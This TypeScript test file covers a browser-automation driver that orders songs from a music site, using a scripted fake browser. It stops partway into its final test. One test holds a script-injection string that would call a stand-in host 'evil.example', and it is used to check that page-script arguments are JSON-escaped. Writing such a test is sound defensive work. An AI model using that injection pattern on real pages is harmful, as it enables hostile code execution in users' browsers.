/**
 * The song driver for Google Flow Music, against a scripted fake browser (a page that goes through states, behind the
 * injected command function). Nothing here reaches the real site. Each test names the wrong variant it catches.
 *
 * `npm test -- src/plugins-bundled/video-factory/flow-music.test.ts`
 */
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import assert from 'node:assert/strict';

const ROOT = mkdtempSync(join(tmpdir(), 'timon-flow-'));
process.env.TIMON_HOME = join(ROOT, 'home');
mkdirSync(process.env.TIMON_HOME, { recursive: true });
const { createFlowMusic } = await import('./flow-music.js');
const { FLOW, PAGE_SOURCES, orderText, pageExpression } = await import('./flow-page.js');
type FlowDeps = import('./flow-music.js').FlowDeps;
test.after(() => { try { rmSync(ROOT, { recursive: true, force: true }); } catch { /* swept later */ } });

const VOICE = 'Layan';
const OUT_OF_PAGE = 'https://accounts.google.com/signin';

function wavBytes(seconds = 2): Buffer {
  const rate = 8000;
  const data = Buffer.alloc(rate * 2 * seconds);
  const head = Buffer.alloc(44);
  head.write('RIFF', 0, 'latin1'); head.writeUInt32LE(36 + data.length, 4); head.write('WAVE', 8, 'latin1');
  head.write('fmt ', 12, 'latin1'); head.writeUInt32LE(16, 16); head.writeUInt16LE(1, 20); head.writeUInt16LE(1, 22);
  head.writeUInt32LE(rate, 24); head.writeUInt32LE(rate * 2, 28); head.writeUInt16LE(2, 32); head.writeUInt16LE(16, 34);
  head.write('data', 36, 'latin1'); head.writeUInt32LE(data.length, 40);
  return Buffer.concat([head, data]);
}

type Knobs = {
  loggedIn?: boolean; hasVocal?: boolean; dupVoice?: boolean; noChip?: boolean; mangleText?: boolean; driftAfterTab?: boolean;
  sendThrows?: boolean; sendIgnored?: boolean; cardDelayMs?: number; downloadDelayMs?: number; cardTitle?: string; noCardIds?: boolean; download?: Buffer;
  reportedSize?: number; noComposer?: boolean;
  /** How the composer button of the beat behaves: the chooser at once, a menu first, or a chooser that takes images only. */
  beatMode?: 'direct' | 'menu' | 'image'; noAttachment?: boolean; processingMs?: number; noAttachButton?: boolean;
};

/** The page of Flow Music as the driver sees it: states, a clock that only `sleep` moves, and a log of what was clicked. */
function fakeBrowser(clock: { t: number }, knobs: Knobs = {}) {
  const k: Knobs = { loggedIn: true, hasVocal: true, cardDelayMs: 35_000, downloadDelayMs: 20_000, download: wavBytes(), ...knobs };
  const s = {
    url: 'about:blank', view: 'blank', composer: '', focused: false, chip: false, sentAt: null as number | null, wavAt: null as number | null,
    menuFocus: null as string | null, running: false,
    cards: ['Old Song'], chat: 'https://www.flowmusic.app/chat/abc',
    chooser: null as { id: string; accept: string } | null, picked: null as { accept: string; label: string } | null, beatAt: null as number | null,
  };
  const log = { uploaded: null as Buffer | null, uploadName: '', uploadChunks: 0, cancels: 0, commits: 0, imageCommits: 0, calls: [] as string[], clicks: [] as string[], sends: 0, wavClicks: 0, typed: [] as string[], deleted: [] as string[], menuOf: [] as number[], expectedSeen: '' };
  const cardId = (index: number): string => `song-00000000-0000-4000-8000-${String(index).padStart(12, '0')}`;
  const visibleCards = (): string[] => (s.sentAt !== null && clock.t >= s.sentAt + k.cardDelayMs! ? [...s.cards, k.cardTitle ?? 'Song Title'] : s.cards);
  const downloadsNow = () => (s.wavAt !== null && clock.t >= s.wavAt
    ? [{ id: 'dl1', name: 'song.wav', mimeType: 'audio/wav', size: k.reportedSize ?? k.download!.length, receivedBytes: k.download!.length, state: 'completed' }]
    : s.wavAt !== null && clock.t >= s.wavAt - 5_000 ? [{ id: 'dl1', name: 'song.wav', mimeType: 'audio/wav', size: 0, receivedBytes: 10, state: 'progressing' }] : []);

  function evaluate(expression: string): unknown {
    const tag = /^\/\*flow:(\w+)\*\//.exec(expression)![1]!;
    const src = PAGE_SOURCES[tag]!;
    const prefix = `/*flow:${tag}*/(${src})(`;
    assert.ok(expression.startsWith(prefix) && expression.endsWith(')'), 'the expression is the constant function with JSON arguments');
    const a = JSON.parse(`[${expression.slice(prefix.length, -1)}]`) as any[];
    log.calls.push(`evaluate:${tag}`);
    switch (tag) {
      case 'state': return { href: s.url, origin: new URL(s.url === 'about:blank' ? 'https://blank.invalid' : s.url).origin, ready: 'complete' };
      case 'hasButton': return s.view === 'login';
      case 'find': {
        const q = a[0];
        if (q.sel === FLOW.composer) return s.view === 'chat' && !k.noComposer ? { x: 40, y: 40, n: 1 } : null;
        if (q.sel.includes('[role="tab"]')) return k.loggedIn && s.view !== 'login' && s.view !== 'blank' ? { x: 1, y: 1, n: 1 } : null;
        if (q.sel === FLOW.menuItem && q.text.includes('add to prompt')) return s.view === 'rowmenu' ? { x: 30, y: 30, n: 1 } : null;
        if (q.sel === FLOW.menuItem && q.text.includes('download')) return s.view === 'cardmenu' || s.view === 'sub' ? { x: 70, y: 70, n: 1 } : null;
        if (q.sel === 'button' && q.label?.[0] === 'add audio or image') return s.view === 'chat' && !k.noAttachButton ? { x: 80, y: 80, n: 1 } : null;
        if (q.sel === FLOW.attachMenuItem) return s.view === 'attachmenu' && q.text.includes('audio') ? { x: 81, y: 81, n: 1 } : null;
        if (q.sel === 'button' && q.label?.[0] === 'send message') return s.view === 'chat' ? { x: 50, y: 50, n: 1 } : null;
        if (q.sel === 'button' && s.view === 'vocals') return k.hasVocal && q.label?.[0] === `more options for ${VOICE}` ? { x: 20, y: 20, n: k.dupVoice ? 2 : 1 } : null;
        if (/button$/.test(q.sel) && String(q.label?.[0]).startsWith(FLOW.cardMorePrefix)) {
          const hits = visibleCards().map((t, i) => ({ t, i })).filter(({ t, i }) => `${FLOW.cardMorePrefix}${t}`.toLowerCase() === String(q.label[0]).toLowerCase()
            && (q.sel === 'button' || q.sel === `[id="${cardId(i)}"] button`));
          if (!hits.length) return null;
          log.menuOf.push(hits[0]!.i);
          return { x: 60, y: 60, n: hits.length };
        }
        return null;
      }
      case 'focusedItem': return s.menuFocus;
      case 'cards': {
        if (s.view !== 'chat') return [];
        // Like the real page: the chat holds the cards with ids, the library beside it lists every title again without one.
        const rows = [...new Set(visibleCards())].map((title) => ({ id: null, title }));
        return k.noCardIds ? rows : [...visibleCards().map((title, i) => ({ id: cardId(i), title })), ...rows];
      }
      case 'composer': {
        log.expectedSeen = a[2];
        if (s.view !== 'chat' || k.noComposer) return { has: false, match: false, empty: true, chip: false };
        // Like the real page: an upload is shown without its ending.
        const shown = s.beatAt !== null && !k.noAttachment && a[3] === log.uploadName.replace(/\.mp3$/, '');
        return { has: true, match: s.composer === a[2], empty: s.composer === '', chip: s.chip, beat: a[3] === null || shown, busy: shown && clock.t < s.beatAt! };
      }
      case 'hookChooser': return true;
      case 'pickedInput': return { picked: s.picked, inputs: [{ accept: 'audio/*,.mp3', label: 'upload audio file' }, { accept: 'image/*', label: 'upload image file' }] };
      case 'focusComposer': s.focused = true; return s.view === 'chat';
      default: throw new Error(`unknown page function ${tag}`);
    }
  }

  function click(x: number, y: number): void {
    const at = `${x},${y}`;
    log.clicks.push(at);
    if (at === '1,1') { s.view = 'vocals'; if (k.driftAfterTab) s.url = OUT_OF_PAGE; return; }
    if (at === '20,20' && s.view === 'vocals') { s.view = 'rowmenu'; return; }
    if (at === '30,30' && s.view === 'rowmenu') { s.view = 'chat'; s.url = s.chat; s.chip = !k.noChip; s.composer = ''; return; }
    if (at === '50,50' && s.view === 'chat') {
      log.sends += 1;
      if (k.sendThrows) throw new Error('socket hang up');
      if (k.sendIgnored) return;
      if (s.composer === log.expectedSeen && s.composer) { s.sentAt = clock.t; s.composer = ''; }
      return;
    }
    if (at === '60,60') { s.view = 'cardmenu'; return; }
    if (at === '80,80' && s.view === 'chat') {
      if (k.beatMode === 'menu') { s.view = 'attachmenu'; return; }
      const accept = k.beatMode === 'image' ? 'image/*' : 'audio/*,.mp3';
      s.chooser = { id: 'chooser1', accept }; s.picked = { accept, label: 'x' };
      return;
    }
    if (at === '81,81' && s.view === 'attachmenu') { s.view = 'chat'; s.chooser = { id: 'chooser1', accept: 'audio/*,.mp3' }; s.picked = { accept: 'audio/*,.mp3', label: 'upload audio file' }; }
  }

  const call: FlowDeps['call'] = async (_profile, command) => {
    const action = String(command.action);
    if (action !== 'evaluate') log.calls.push(action);
    // Like the desktop: a closed profile answers its status and refuses everything else.
    if (!s.running && action === 'status') return { running: false, tabs: [], activeTabId: null, downloads: [] };
    if (!s.running && action !== 'start') throw new Error('The requested browser profile is not running.');
    switch (action) {
      case 'start': s.running = true; return {};
      case 'fileUploadBegin': assert.equal(command.chooserId, s.chooser?.id); log.uploaded = Buffer.alloc(0); log.uploadName = String(command.name); return { uploadId: 'u1', offset: 0 };
      case 'fileUploadChunk': {
        const part = Buffer.from(String(command.data), 'base64');
        assert.equal(command.offset, log.uploaded!.length); assert.ok(part.length <= 128 * 1024);
        log.uploaded = Buffer.concat([log.uploaded!, part]); log.uploadChunks += 1;
        return { uploadId: 'u1', offset: log.uploaded.length };
      }
      case 'fileUploadCommit':
        assert.equal(command.chooserId, s.chooser?.id);
        if (!/audio|mp3/.test(s.chooser!.accept)) log.imageCommits += 1;
        log.commits += 1; s.chooser = null; s.beatAt = clock.t + (k.processingMs ?? 8_000); return {};
      case 'fileUploadCancel': log.cancels += 1; s.chooser = null; return {};
      case 'status': return { running: true, fileChooser: s.chooser ? { id: s.chooser.id, multiple: false } : null, tabs: [{ id: 't1', url: s.url }], activeTabId: 't1', downloads: downloadsNow() };
      case 'navigate': {
        const url = String(command.url);
        if (!k.loggedIn && url.startsWith(FLOW.origin)) { s.url = OUT_OF_PAGE; s.view = 'login'; return {}; }
        s.url = url;
        s.view = url.includes('/library') ? 'library' : 'chat';
        return {};
      }
      case 'evaluate': return { result: evaluate(String(command.expression)) };
      case 'input': {
        const e = command.event as { type: string; x?: number; y?: number; text?: string; key?: string };
        if (e.type === 'move') {
          // Like the real menu: hovering "Download" focuses it, any other move closes the submenu.
          if (`${e.x},${e.y}` === '70,70' && s.view === 'cardmenu') s.menuFocus = 'download';
          else if (s.view === 'sub') { s.view = 'cardmenu'; s.menuFocus = null; }
          return {};
        }
        if (e.type === 'key') {
          const items = ['m4a', 'mp3', 'wav', 'as stems'];
          if (e.key === 'ArrowRight' && s.menuFocus === 'download') { s.view = 'sub'; s.menuFocus = items[0]!; }
          else if (e.key === 'ArrowDown' && s.view === 'sub') s.menuFocus = items[Math.min(items.indexOf(s.menuFocus!) + 1, items.length - 1)]!;
          else if (e.key === 'Enter' && s.view === 'sub') {
            assert.equal(s.menuFocus, 'wav', 'only the WAV item is chosen');
            log.wavClicks += 1;
            s.wavAt = clock.t + k.downloadDelayMs!;
            s.view = 'chat'; s.menuFocus = null;
          }
          return {};
        }
        if (e.type === 'click') { click(e.x!, e.y!); return {}; }
        if (e.type === 'text') { log.typed.push(e.text!); s.composer = (k.mangleText ? `${e.text}!` : e.text!); return {}; }
        throw new Error('unknown input');
      }
      case 'downloadRead': {
        const bytes = k.download!;
        const offset = Number(command.offset);
        const part = bytes.subarray(offset, offset + Number(command.length));
        return { data: part.toString('base64'), offset, size: bytes.length, eof: offset + part.length >= bytes.length };
      }
      case 'downloadDelete': log.deleted.push(String(command.downloadId)); return {};
      default: throw new Error(`unexpected command ${action}`);
    }
  };
  return { call, log, state: s, knobs: k };
}

type RunKnobs = { fail?: 'spawn' | 'timeout' | 'code' | 'encode' | 'ffmpeg-missing' | 'big'; block?: boolean; noTool?: boolean };
type LocalRun = NonNullable<FlowDeps['run']>;

let counter = 0;
function world(knobs: Knobs = {}, options: { general?: string | null; run?: RunKnobs } = {}) {
  const dir = mkdtempSync(join(ROOT, 'w-'));
  const studio = join(dir, 'studio');
  mkdirSync(join(studio, 'ablauf'), { recursive: true });
  writeFileSync(join(studio, 'ablauf', 'studio.mjs'), '// stand-in');
  if (!options.run?.noTool) {
    mkdirSync(join(studio, 'werkzeuge', 'stimmvergleich', '.venv', 'Scripts'), { recursive: true });
    writeFileSync(join(studio, 'werkzeuge', 'stimmvergleich', 'ohne_stimme.py'), '# stand-in');
    writeFileSync(join(studio, 'werkzeuge', 'stimmvergleich', '.venv', 'Scripts', 'python.exe'), '');
  }
  const clock = { t: 1_800_000_000_000 };
  const browser = fakeBrowser(clock, knobs);
  // The local programs never run: a stand-in writes what the real ones would.
  const runs: { program: string; args: string[]; cwd: string; timeoutMs: number }[] = [];
  const rk: RunKnobs = options.run ?? {};
  const run: LocalRun = async (program, args, opts) => {
    runs.push({ program, args, cwd: opts.cwd, timeoutMs: opts.timeoutMs });
    const ok = { code: 0, timedOut: false, aborted: false, spawnError: null, stderrTail: '' };
    if (rk.block) await new Promise<void>((r) => opts.signal.addEventListener('abort', () => r(), { once: true }));
    if (opts.signal.aborted) return { ...ok, code: null, aborted: true };
    const strip = program.endsWith('python.exe');
    if (strip) {
      if (rk.fail === 'spawn') return { ...ok, code: null, spawnError: 'ENOENT' };
      if (rk.fail === 'timeout') return { ...ok, code: null, timedOut: true };
      if (rk.fail === 'code') return { ...ok, code: 1, stderrTail: 'boom' };
      writeFileSync(args[2]!, wavBytes(1)); writeFileSync(args[3]!, wavBytes(1));
      return ok;
    }
    if (rk.fail === 'ffmpeg-missing') return { ...ok, code: null, spawnError: 'ENOENT' };
    if (rk.fail === 'encode') return { ...ok, code: 1 };
    writeFileSync(args[args.length - 1]!, Buffer.alloc(rk.fail === 'big' ? 9_600_000 : 1_000, 7));
    return ok;
  };
  const told: { general: string; title: string; body: string; job: string; chat: string | null }[] = [];
  const state = {
    enabled: true, library: '', voice: VOICE, max: 5, held: false, inUse: false, general: options.general === undefined ? 'Jarvis' : options.general,
    profile: { id: 'bp-test' } as { id: string } | null,
  };
  const deps = (): FlowDeps => ({
    studioDir: () => studio,
    file: join(dir, 'home', 'songs.json'),
    libraryDir: () => state.library,
    now: () => clock.t,
    sleep: async (ms) => { clock.t += ms; await new Promise((r) => setImmediate(r)); },
    settings: () => ({ enabled: state.enabled, voice: state.voice, maxPerDay: state.max }),
    profile: () => state.profile,
    call: browser.call,
    run,
    inUse: () => state.inUse,
    general: () => state.general,
    tell: (general, title, body, job, chat) => { told.push({ general, title, body, job, chat: chat ?? null }); },
    workdayHeld: () => state.held,
    log: () => {},
  });
  const draft = (name: string, extra: Record<string, unknown> = {}, file = 'lied-auftrag.json'): string => {
    const folder = join(studio, 'lieder-auftraege', name);
    mkdirSync(folder, { recursive: true });
    const path = join(folder, file);
    if (typeof extra.vorlage === 'string' && /^[\w .-]+$/.test(extra.vorlage)) writeFileSync(join(folder, extra.vorlage), 'not really audio');
    writeFileSync(path, JSON.stringify({
      name, titel: 'Ana w Ana', sprache: 'en', text: '[Verse 1]\nline one of the song\nline two of the song\n[Chorus]\nsing it again', stil: 'warm oud, soft percussion, slow tempo', sekunden: 150, ...extra,
    }));
    return path;
  };
  const settle = async (check: () => boolean, rounds = 4000): Promise<void> => {
    for (let i = 0; i < rounds && !check(); i++) await new Promise((r) => setImmediate(r));
    assert.ok(check(), 'the state was reached');
  };
  return { dir, studio, clock, browser, runs, told, state, deps, draft, settle, make: () => createFlowMusic(deps()), wav: (name: string) => join(studio, 'lieder', name, 'lied', `${name}.wav`) };
}

/** Lets the periodic round run (as the daemon's timer does) until the song reaches a phase. */
async function drain(flow: ReturnType<typeof createFlowMusic>, name: string, wanted: string): Promise<void> {
  for (let i = 0; i < 60 && phase(flow, name) !== wanted; i++) {
    await flow.tick({ force: true });
    for (let j = 0; j < 30; j++) await new Promise((r) => setImmediate(r));
  }
  assert.equal(phase(flow, name), wanted);
}

const nameOf = (): string => `lied-${++counter}`;
const phase = (flow: ReturnType<typeof createFlowMusic>, name: string): string | undefined => flow.load().songs.find((x) => x.name === name)?.phase;

test('happy path: the vocal is attached, exactly one order is sent, the WAV is checked and saved, the General is woken once', async () => {
  const w = world(); const flow = w.make(); const name = nameOf();
  const r = await flow.handle('song', w.draft(name));
  assert.equal(r.status, 'ordered');
  await w.settle(() => phase(flow, name) === 'done');
  assert.equal(w.browser.log.sends, 1, 'one send click');
  assert.equal(w.browser.log.wavClicks, 1, 'the download is clicked once');
  const song = flow.load().songs[0]!;
  assert.equal(w.browser.state.composer, '', 'the order left the composer');
  assert.equal(song.order, orderText({ name, titel: 'Ana w Ana', sprache: 'en', text: '[Verse 1]\nline one of the song\nline two of the song\n[Chorus]\nsing it again', stil: 'warm oud, soft percussion, slow tempo', sekunden: 150 }, VOICE));
  assert.ok(w.browser.log.typed[0] === song.order, 'the typed text is the fixed order');
  assert.ok(!/[\r\n]/.test(song.order), 'one line: Enter would send');
  const file = w.wav(name);
  assert.ok(readFileSync(file).equals(w.browser.knobs.download!), 'bytes arrive unchanged');
  assert.deepEqual(w.browser.log.deleted, ['dl1'], 'the download is removed from the browser afterwards');
  assert.equal(readdirSync(join(file, '..')).length, 1, 'no .part file is left');
  assert.equal(w.told.length, 1, 'one wake');
  assert.match(w.told[0]!.body, /listen to it first; never publish/);
  assert.match(w.told[0]!.title, /finished/);
  assert.ok(song.seconds && Math.abs(song.seconds - 2) < 0.01, 'length from the WAV header');
});

test('the order text is one line: line breaks of the lyrics become " / " and section tags stay', () => {
  const t = orderText({ name: 'x1', titel: 'T', sprache: 'de', text: '[Verse]\r\nfirst line here\n\nsecond line here', stil: 'ten chars at least', sekunden: 195 }, VOICE);
  assert.ok(!/[\r\n]/.test(t));
  assert.ok(t.includes('LYRICS: [Verse] / first line here / second line here'));
  assert.ok(t.includes('about 3:15 minutes with Lyria 4. Title: T.'));
  assert.ok(t.includes('attached vocal "Layan"'));
});

test('the order names the language of the lyrics: German and English never ask for Arabic, Arabic keeps its accent', () => {
  const order = (sprache: 'de' | 'en' | 'ar') => orderText({ name: 'x1', titel: 'T', sprache, text: 'a line that is long enough', stil: 'ten chars at least' }, VOICE);
  for (const [sprache, language] of [['de', 'German'], ['en', 'English']] as const) {
    assert.ok(order(sprache).includes(`Sing exactly these lyrics in ${language}, do not change`));
    assert.ok(order(sprache).includes(`native ${language} pronunciation`));
    assert.doesNotMatch(order(sprache), /Arabic|Lebanese/);
  }
  assert.ok(order('ar').includes('same Lebanese accent. '));
  assert.ok(order('ar').includes('Sing exactly these lyrics in Lebanese Arabic, do not change'));
});

test('every page script compiles and its arguments only ever travel as JSON (no raw concatenation)', () => {
  for (const [name, src] of Object.entries(PAGE_SOURCES)) assert.doesNotThrow(() => new Function(`return (${src});`), name);
  const evil = 'a"); fetch("https://evil.example"); ("';
  const e = pageExpression('cards', evil);
  assert.ok(e.endsWith(`(${PAGE_SOURCES.cards})(${JSON.stringify(evil)})`));
});

test('not signed in (the page lands on another host): nothing is sent, the General hears once, the same name can be ordered again', async () => {
  const w = world({ loggedIn: false }); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await w.settle(() => phase(flow, name) === 'login_needed');
  assert.equal(w.browser.log.sends, 0);
  assert.equal(w.told.length, 1);
  assert.match(w.told[0]!.body, /not signed in/);
  assert.match(w.told[0]!.body, /Nothing was sent/);
  w.browser.knobs.loggedIn = true;
  assert.equal((await flow.handle('song', w.draft(name))).status, 'ordered', 'nothing went out, so the name is free');
  await w.settle(() => phase(flow, name) === 'done');
});

test('the saved vocal is not in the library: failed, nothing sent; two rows with the name: refused as ambiguous', async () => {
  const a = world({ hasVocal: false }); const fa = a.make(); const na = nameOf();
  await fa.handle('song', a.draft(na));
  await a.settle(() => phase(fa, na) === 'failed');
  assert.equal(fa.load().songs[0]!.note, 'vocal_missing');
  assert.equal(a.browser.log.sends, 0);
  const b = world({ dupVoice: true }); const fb = b.make(); const nb = nameOf();
  await fb.handle('song', b.draft(nb));
  await b.settle(() => phase(fb, nb) === 'failed');
  assert.equal(fb.load().songs[0]!.note, 'vocal_ambiguous');
  assert.equal(b.browser.log.sends, 0);
});

test('no vocal chip in the composer, or a text that is not exactly the order: nothing is sent', async () => {
  const a = world({ noChip: true }); const fa = a.make(); const na = nameOf();
  await fa.handle('song', a.draft(na));
  await a.settle(() => phase(fa, na) === 'failed');
  assert.equal(fa.load().songs[0]!.note, 'chip_missing');
  assert.equal(a.browser.log.sends, 0);
  const b = world({ mangleText: true }); const fb = b.make(); const nb = nameOf();
  await fb.handle('song', b.draft(nb));
  await b.settle(() => phase(fb, nb) === 'failed');
  assert.equal(fb.load().songs[0]!.note, 'text_mismatch');
  assert.equal(b.browser.log.sends, 0);
});

test('no composer on the page counts as not signed in', async () => {
  const w = world({ noComposer: true }); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await w.settle(() => phase(flow, name) === 'login_needed');
  assert.equal(w.browser.log.sends, 0);
});

test('the tab leaves the Flow Music origin in the middle: not one more click is made', async () => {
  const w = world({ driftAfterTab: true }); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await w.settle(() => phase(flow, name) === 'login_needed');
  assert.equal(w.browser.log.clicks.filter((c) => c !== '1,1').length, 0, 'only the click that caused the drift');
  assert.equal(w.browser.log.sends, 0);
});

test('a failure while sending leaves the song unclear: it is never sent again, not by tick, not by a new order', async () => {
  const w = world({ sendThrows: true }); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await w.settle(() => phase(flow, name) === 'unclear');
  assert.equal(w.told.length, 1);
  assert.match(w.told[0]!.body, /NOT sent again/);
  await flow.tick({ force: true }); await flow.tick({ force: true });
  assert.equal(w.browser.log.sends, 1);
  assert.equal((await flow.handle('song', w.draft(name))).status, 'already_ordered');
});

test('a crash between "sending" and the answer (daemon restart): after the restart the song is unclear and nothing is clicked', async () => {
  const w = world(); const name = nameOf();
  const first = w.make();
  await first.handle('song', w.draft(name));
  await w.settle(() => phase(first, name) === 'done');
  // The saved file as a crash after the intent was written would have left it.
  const file = join(w.dir, 'home', 'songs.json');
  const saved = JSON.parse(readFileSync(file, 'utf8'));
  Object.assign(saved.songs[0], { phase: 'sending', file: null, sent: [], pending: null });
  writeFileSync(file, JSON.stringify(saved));
  const before = w.browser.log.sends;
  const second = w.make();
  assert.equal(phase(second, name), 'unclear');
  await second.tick({ force: true });
  assert.equal(w.browser.log.sends, before, 'no second send');
  assert.equal(w.told.filter((t) => /unclear/.test(t.title)).length, 1);
});

test('restart after "sent": the new daemon goes on looking for the card and downloads once; a done song does nothing', async () => {
  const w = world({ cardDelayMs: 10 * 60_000 }); const name = nameOf();
  const first = w.make();
  await first.handle('song', w.draft(name));
  await w.settle(() => first.load().songs[0]!.phase === 'sent' && w.browser.log.calls.filter((c) => c === 'evaluate:cards').length > 4);
  first.dispose();
  const second = w.make();
  assert.equal(phase(second, name), 'sent');
  w.clock.t += 11 * 60_000;
  // Timon was closed in between: the browser profile is closed too.
  w.browser.state.running = false;
  await second.tick();
  await w.settle(() => phase(second, name) === 'done');
  assert.equal(w.browser.log.sends, 1);
  assert.equal(w.browser.log.wavClicks, 1);
  const calls = w.browser.log.calls.length;
  await second.tick(); await second.tick();
  assert.equal(w.browser.log.calls.length, calls, 'a finished song costs no browser call');
  assert.equal(w.told.length, 1);
});

test('a slow download (100 s) is waited for; one that never comes ends in a failure after the single click', async () => {
  const a = world({ downloadDelayMs: 100_000 }); const fa = a.make(); const na = nameOf();
  await fa.handle('song', a.draft(na));
  await a.settle(() => phase(fa, na) === 'done');
  assert.equal(a.browser.log.wavClicks, 1);
  const b = world({ downloadDelayMs: 40 * 60_000 }); const fb = b.make(); const nb = nameOf();
  await fb.handle('song', b.draft(nb));
  await drain(fb, nb, 'failed');
  assert.equal(fb.load().songs[0]!.note, 'download_timeout');
  assert.equal(b.browser.log.wavClicks, 1, 'never clicked a second time');
  assert.ok(!existsSync(b.wav(nb)));
  assert.match(b.told[0]!.body, /only the download failed/);
});

test('a download that is no WAV, or whose size differs from the browser\'s report, is not kept', async () => {
  const a = world({ download: Buffer.from('this is not a wave file at all, just some bytes that are long enough') }); const fa = a.make(); const na = nameOf();
  await fa.handle('song', a.draft(na));
  await a.settle(() => phase(fa, na) === 'failed');
  assert.equal(fa.load().songs[0]!.note, 'bad_wav');
  assert.ok(!existsSync(a.wav(na)));
  assert.deepEqual(readdirSync(join(a.studio, 'lieder', na, 'lied')), [], 'no partial file');
  const b = world({ reportedSize: 123 }); const fb = b.make(); const nb = nameOf();
  await fb.handle('song', b.draft(nb));
  await b.settle(() => phase(fb, nb) === 'failed');
  assert.equal(fb.load().songs[0]!.note, 'size_mismatch');
  assert.ok(!existsSync(b.wav(nb)));
});

test('one song at a time, a name is never ordered twice, and a saved file is never overwritten', async () => {
  const w = world({ cardDelayMs: 5 * 60_000 }); const flow = w.make(); const one = nameOf(); const two = nameOf();
  assert.equal((await flow.handle('song', w.draft(one))).status, 'ordered');
  await w.settle(() => phase(flow, one) === 'sent');
  const busy = await flow.handle('song', w.draft(two));
  assert.equal(busy.status, 'busy');
  assert.equal(w.browser.log.sends, 1);
  await drain(flow, one, 'done');
  assert.equal((await flow.handle('song', w.draft(one))).status, 'already_exists', 'the file is there');
  rmSync(w.wav(one));
  assert.equal((await flow.handle('song', w.draft(one))).status, 'already_ordered', 'the name was used');
  mkdirSync(join(w.studio, 'lieder', two, 'lied'), { recursive: true });
  writeFileSync(w.wav(two), 'precious');
  assert.equal((await flow.handle('song', w.draft(two))).status, 'already_exists');
  assert.equal(readFileSync(w.wav(two), 'utf8'), 'precious');
});

test('the daily limit counts every order that reached sending, also an unclear one, and ends with the day', async () => {
  const w = world({ sendThrows: true }); w.state.max = 2; const flow = w.make();
  const a = nameOf(); const b = nameOf(); const c = nameOf();
  await flow.handle('song', w.draft(a));
  await w.settle(() => phase(flow, a) === 'unclear');
  await flow.handle('song', w.draft(b));
  await w.settle(() => phase(flow, b) === 'unclear');
  const third = await flow.handle('song', w.draft(c));
  assert.equal(third.status, 'daily_limit');
  assert.equal(w.browser.log.sends, 2);
  w.clock.t += 26 * 3600_000;
  assert.equal((await flow.handle('song', w.draft(c))).status, 'ordered');
});

test('the off switch: nothing is ordered and the browser is not touched', async () => {
  const w = world(); w.state.enabled = false; const flow = w.make(); const name = nameOf();
  assert.equal((await flow.handle('song', w.draft(name))).status, 'not_enabled');
  await flow.tick({ force: true });
  assert.equal(w.browser.log.calls.length, 0);
  assert.equal(flow.load().songs.length, 0);
});

test('an end-of-workday run holds new orders', async () => {
  const w = world(); w.state.held = true; const flow = w.make();
  assert.equal((await flow.handle('song', w.draft(nameOf()))).status, 'held');
  assert.equal(w.browser.log.calls.length, 0);
});

test('only a lied-auftrag.json inside the studio folder is taken; unknown keys and bad values are refused', async () => {
  const w = world(); const flow = w.make(); const name = nameOf();
  const outside = join(w.dir, 'lied-auftrag.json');
  writeFileSync(outside, '{}');
  assert.equal((await flow.handle('song', outside)).status, 'refused', 'outside the folder');
  assert.equal((await flow.handle('song', join(w.studio, '..', 'studio', '..', 'lied-auftrag.json'))).status, 'refused', 'with ..');
  assert.equal((await flow.handle('song', w.draft(name, {}, 'drehbuch.json'))).status, 'refused', 'another file name');
  for (const extra of [{ extra: 1 }, { name: 'Bad Name' }, { titel: 'two\nlines' }, { titel: '' }, { text: 'too short' }, { text: 'x'.repeat(4001) }, { stil: 'short' }, { sprache: undefined }, { sprache: 'fr' }, { sekunden: 30 }, { sekunden: 301 }, { sekunden: 90.5 }]) {
    const r = await flow.handle('song', w.draft(nameOf(), extra));
    assert.equal(r.status, 'invalid', JSON.stringify(extra).slice(0, 40));
  }
  assert.equal(w.browser.log.calls.length, 0, 'the browser was never started for a refused order');
  assert.equal(flow.load().songs.length, 0);
});

test('a person using the profile is not fought: the song waits as browser_in_use and goes on when they are done', async () => {
  const w = world(); w.state.inUse = true; const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await w.settle(() => flow.load().songs[0]!.note === 'browser_in_use');
  assert.equal(w.browser.log.calls.length, 0, 'not even a look at the page');
  assert.equal(phase(flow, name), 'queued');
  w.state.inUse = false;
  await flow.tick({ force: true });
  await w.settle(() => phase(flow, name) === 'done');
  assert.equal(w.browser.log.sends, 1);
});

test('text from the page never reaches the General: only the order\'s own words', async () => {
  const w = world({ cardTitle: 'PAGE-SECRET-TITLE-9f3' }); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await w.settle(() => phase(flow, name) === 'done');
  const everything = JSON.stringify(w.told);
  assert.ok(!everything.includes('PAGE-SECRET-TITLE-9f3'));
  assert.ok(!everything.includes('Old Song'));
});

test('song_status lists songs or names one; an unknown name is unknown', async () => {
  const w = world(); const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await w.settle(() => phase(flow, name) === 'done');
  const list = await flow.handle('song_status', undefined);
  assert.equal((list.songs as unknown[]).length, 1);
  assert.equal(((await flow.handle('song_status', name)).song as { phase: string }).phase, 'done');
  assert.equal((await flow.handle('song_status', 'nope-nope')).status, 'unknown');
});

test('a finished song is also copied to <library>/Musik/<name>.wav; the original stays; an empty setting copies nothing', async () => {
  const w = world(); const lib = join(w.dir, 'library'); mkdirSync(lib); w.state.library = lib;
  const flow = w.make(); const name = nameOf();
  await flow.handle('song', w.draft(name));
  await w.settle(() => phase(flow, name) === 'done');
  assert.ok(readFileSync(join(lib, 'Musik', `${name}.wav`)).equals(w.browser.knobs.download!));
  assert.ok(existsSync(w.wav(name)), 'the original stays in the studio');
  assert.match(w.told[0]!.body, /library folder as Musik\//);
  const off = world(); const fo = off.make(); const no = nameOf();
  await fo.handle('song', off.draft(no));
  await off.settle(() => phase(fo, no) === 'done');
  assert.equal(fo.load().songs[0]!.library?.name, null);
  assert.ok(!existsSync(join(off.dir, 'library')));
});

test('the library copy never overwrites: a taken name gets " 2", " 3"; the earlier file keeps its bytes', async () => {
